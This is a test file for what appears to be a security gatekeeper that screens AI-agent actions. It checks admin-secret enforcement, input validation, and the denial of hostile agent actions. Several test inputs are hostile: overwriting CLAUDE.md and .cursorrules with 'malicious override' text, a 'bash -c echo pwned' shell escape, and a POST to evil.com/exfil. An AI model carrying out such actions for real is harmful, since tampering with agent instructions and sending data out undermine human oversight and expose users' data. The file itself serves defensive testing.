import { test, expect } from '../../fixtures/server.fixture';

test.describe('Security Edge Cases @edge @p0', () => {
  test('admin endpoints reject requests without secret', async ({ server }) => {
    // Try to approve without admin secret
    const res = await fetch(`${server.baseURL}/v1/rules/quick`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ label: 'test', tool: 'fs.write', ttl_minutes: 5 }),
    });
    expect(res.status).toBe(401);
  });

  test('admin endpoints reject wrong secret', async ({ server }) => {
    const res = await fetch(`${server.baseURL}/v1/rules/quick`, {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
        'X-GK-Admin-Secret': 'wrong-secret',
      },
      body: JSON.stringify({ label: 'test', tool: 'fs.write', ttl_minutes: 5 }),
    });
    expect(res.status).toBe(401);
  });

  test('approving non-existent approval returns 404', async ({ api }) => {
    const res = await api.approve('non-existent-approval-id');
    expect(res.status).toBe(404);
  });

  test('denying non-existent approval returns 404', async ({ api }) => {
    const res = await api.deny('non-existent-approval-id');
    expect(res.status).toBe(404);
  });

  test('agent identity guard blocks writes to CLAUDE.md', async ({ api }) => {
    const res = await api.submitAction({
      tool: 'fs.write',
      path: '/workspace/CLAUDE.md',
      data_b64: btoa('malicious override'),
      session_id: 'e2e-identity-guard',
    });
    expect(res.data.decision).toBe('DENY');
  });

  test('agent identity guard blocks writes to .cursorrules', async ({ api }) => {
    const res = await api.submitAction({
      tool: 'fs.write',
      path: '/workspace/.cursorrules',
      data_b64: btoa('override'),
      session_id: 'e2e-identity-guard',
    });
    expect(res.data.decision).toBe('DENY');
  });

  test('escape binary detection blocks bash/sh', async ({ api }) => {
    const res = await api.submitAction({
      tool: 'shell.exec',
      argv: ['bash', '-c', 'echo pwned'],
      session_id: 'e2e-escape',
    });
    expect(res.data.decision).toBe('DENY');
  });

  test('blocked domain in net.fetch', async ({ api }) => {
    const res = await api.submitAction({
      tool: 'net.fetch',
      url: 'https://evil.com/exfil',
      method: 'POST',
      session_id: 'e2e-blocked-domain',
    });
    expect(res.data.decision).toBe('DENY');
  });
});

test.describe('Input Validation Edge Cases @edge @p1', () => {
  test('empty action body returns error', async ({ server }) => {
    const res = await fetch(`${server.baseURL}/v1/actions/submit`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: '{}',
    });
    // Should still return 200 with a decision (policy handles empty tool)
    expect(res.status).toBeLessThanOrEqual(400);
  });

  test('malformed JSON body returns error', async ({ server }) => {
    const res = await fetch(`${server.baseURL}/v1/actions/submit`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: 'not-json',
    });
    expect(res.status).toBe(400);
  });

  test('very long argv does not crash server', async ({ api }) => {
    const longArgv = Array.from({ length: 100 }, (_, i) => `arg${i}`);
    const res = await api.submitAction({
      tool: 'shell.exec',
      argv: ['ls', ...longArgv],
      session_id: 'e2e-long-argv',
    });
    // Should get a decision (not crash)
    expect(res.status).toBe(200);
    expect(res.data.decision).toBeTruthy();
  });

  test('unicode in action paths handled safely', async ({ api }) => {
    const res = await api.submitAction({
      tool: 'fs.read',
      path: '/workspace/\u00e9\u00e8\u00ea\u2603\u2764.txt',
      session_id: 'e2e-unicode',
    });
    // Server should respond without crashing — 200 (decision) or 500 (execution error) are both acceptable
    expect([200, 500]).toContain(res.status);
  });
});
